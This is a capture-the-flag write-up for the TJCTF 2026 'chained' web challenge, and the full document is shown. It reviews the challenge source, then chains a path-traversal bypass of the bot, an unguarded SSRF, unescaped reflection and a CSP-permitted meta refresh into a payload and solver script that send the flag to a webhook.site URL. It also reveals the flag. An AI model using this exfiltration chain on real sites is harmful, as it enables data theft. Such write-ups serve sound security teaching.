# TJCTF 2026 — web/chained

**Category:** Web
**Points:** 189
**Solves:** 313 (at submission time)
**Author:** grace
**Description:** *"i designed my own admin bot! and i included an admin page that should be super duper secure..."*

**Flag:** `tjctf{ch41n3d_o340e934l35d}`

---

## TL;DR

A four-stage chain:

1. **Path-traversal in admin-bot URL regex** — the bot accepts URLs starting with `https://chained.tjc.tf/admin/`, but allows `..` in the path. Browser normalizes `/admin/..` → `/`, so the bot's puppeteer ends up at the SSRF endpoint instead of the admin endpoint.
2. **SSRF (GET handler missing the blacklist)** — `isSafe()` is only called on `POST /`. The `GET /` handler fetches whatever URL we pass, no blacklist applied. Trivially reach `127.0.0.1:5000/admin`.
3. **`/admin` returns user-controlled `q` as the body** (intended to be loaded as `<script>` from same-origin). Via SSRF, the body lands inside `{{ q | safe }}` in the index template — unescaped.
4. **CSP allows everything we need for meta-refresh exfil** — CSP blocks inline JS and cross-origin fetches, but does **not** restrict top-level navigation or `<meta http-equiv="refresh">`. Inject a meta refresh that navigates to a webhook URL. Because the admin bot appends `FLAG` to the URL it visits, the flag ends up appended to the meta refresh target → webhook logs the GET with flag in querystring.

---

## Source Code Review

### `app.py`
```python
def isSafe(url):
    blacklist={'127', 'local', '2130706433', '017700000001', '::1',
               '0.0.0.0', '[::]', 'ffff', '0.0.0.0', '0x', '..', '%2e%2e', '@'}
    return all([i not in url.lower() for i in blacklist])

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == 'POST':
        url = request.form['url'] or ''
        if not isSafe(url): return 'Access denied...'           # ← blacklist ONLY here
        return redirect(url_for('index', url=url))
    url = request.args.get('url') or ''
    if url:
        desc = 'The admin will visit your URL.'
        try: req = 'Your response: ' + requests.get(url, timeout=4).text   # ← unrestricted SSRF on GET
        except: return 'Uh-oh... Try again!'
    return render_template('index.html', q=req, desc=desc)

@app.route('/admin')
def js():
    if request.remote_addr != '127.0.0.1': return 'Access denied...'
    query = request.args.get("q", "")
    return query, 200, {'Content-Type': 'application/javascript'}
```

### `index.html`
```html
<meta http-equiv="Content-Security-Policy"
      content="default-src 'self'; script-src 'self'; style-src 'self';
               img-src 'none'; object-src 'none'; manifest-src 'none';">
...
<h3> {{ q | safe }} </h3>     <!-- unescaped reflection -->
```

### `admin-bot.js`
```javascript
import flag from './flag.txt';
export default {
    urlRegex: /^https:\/\/chained\.tjc\.tf\/admin\//,
    handler: async (url, ctx) => {
        const page = await ctx.newPage();
        await page.goto(url + flag, { timeout: 3000, waitUntil: 'domcontentloaded' });
        await sleep(5000);
    }
};
```

Critical observations:
- The bot **appends the flag to whatever URL you submit**.
- The regex check is on the *submitted* string, before the browser normalizes it. Anything starting with `https://chained.tjc.tf/admin/` passes — including `https://chained.tjc.tf/admin/..?...`.
- `/admin` has IP-based auth — externally returns `Access denied`. So we can only reach it via the server's own SSRF.
- CSP forbids inline scripts and cross-origin resource loading. Allowed: same-origin scripts, and top-level navigation (no `navigate-to` directive set).

---

## The Chain

```
admin bot
   ↓ regex check passes ("starts with /admin/")
   ↓ navigates to URL + flag
browser of bot
   ↓ normalizes /admin/..  →  /
   ↓ GET /?url=http://0:5000/admin?q=<meta...>FLAG
Flask GET handler  (no isSafe check)
   ↓ requests.get('http://0:5000/admin?q=<meta...>FLAG')
internal /admin  (remote_addr = 127.0.0.1 ✓)
   ↓ returns "<meta http-equiv=refresh content=0;url=https://webhook/?FLAG>" as JS body
Flask reflects body into  <h3> Your response: ... </h3>   (via {{ q | safe }})
bot's browser parses HTML  →  sees <meta refresh>
   ↓ top-level navigation to webhook  (CSP does not block)
webhook.site logs the GET — FLAG visible in the query string
```

### Bypass details

**Hostname bypass.** `isSafe` blacklists `127`, `local`, `2130706433`, `0x`, etc. — but not the bare `0`. `http://0:5000/` reaches loopback on most stacks. (Not actually needed here because GET has no isSafe check, but it's the natural choice if you ever needed it.)

**Path-traversal in submitted URL.** `..` is in the blacklist — but only `isSafe` checks for it, and `isSafe` is only on POST. The bot URL never touches `isSafe`, so `/admin/..` flies through.

**Semicolon swallowing.** First attempt sent `content=0;url=...` literally and the inner Werkzeug split the `q` value at the `;`, killing the meta tag. Fixed by double-encoding the `;` (`%253B` in the outer URL → `%3B` after Flask decodes → `%3B` survives Werkzeug param split at internal `/admin` → decoded to `;` only when reading the final `q` value).

**Unquoted meta attribute.** The injection ends with `url=https://webhook/?` and the flag is appended after that. By using **unquoted** `content=`, the HTML5 parser ends the attribute value at the next whitespace — exactly the space before `</h3>`. So the value becomes `0;url=https://webhook/?FLAG`, cleanly.

**CSP non-blockers.** With `default-src 'self'`:
- `<script>` inline → blocked
- `fetch('//attacker')` → blocked (connect-src falls back to default-src)
- `<img src=...>` → `img-src 'none'` blocks
- `<iframe src=...>` → blocked
- **Top-level navigation via `<meta refresh>` → NOT blocked** (`navigate-to` directive absent)

---

## Final Payload

```
https://chained.tjc.tf/admin/..?url=http%3A%2F%2F0%3A5000%2Fadmin%3Fq%3D%3Cmeta%20http-equiv%3Drefresh%20content%3D0%253Burl%3Dhttps%3A%2F%2Fwebhook.site%2F<UUID>%2F%3F
```

Decoded for clarity:
```
https://chained.tjc.tf/admin/..?url=http://0:5000/admin?q=<meta http-equiv=refresh content=0%3Burl=https://webhook.site/<UUID>/?
```

Submit to `https://admin-bot.tjctf.org/chained` (reCAPTCHA, so paste in browser).

Webhook log captured:
```
GET /?tjctf{ch41n3d_o340e934l35d}
Referer: https://chained.tjc.tf/
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ...   (puppeteer headless)
```

**Flag:** `tjctf{ch41n3d_o340e934l35d}`

---

## Solver script

```python
#!/usr/bin/env python3
from urllib.parse import quote
WEBHOOK = "https://webhook.site/<UUID>"   # replace
META = f"<meta http-equiv=refresh content=0%3Burl={WEBHOOK}/?"
INNER = f"http://0:5000/admin?q={META}"
URL = f"https://chained.tjc.tf/admin/..?url={quote(INNER, safe='')}"
print(URL)
# paste in https://admin-bot.tjctf.org/chained
```

---

## Why this challenge is good

Four small bugs that are individually low-impact but compose to full account-takeover-class exfil:

1. `isSafe()` gate placed on POST only — classic "validate at one entry point, ignore the others"
2. Admin bot URL regex matches a prefix, not the normalized path
3. `/admin` returns user input as JS body without escaping — fine as long as you trust 127.0.0.1, but combined with SSRF that trust is rented
4. CSP omits `navigate-to` — every reasonable XSS sink is blocked, except the one nobody usually thinks about

A clean lesson in chained-vulnerability thinking — single defenses (CSP, IP allowlist, path regex, SSRF blacklist) are all present and all bypassed by composition. The challenge name `chained` is on the nose.
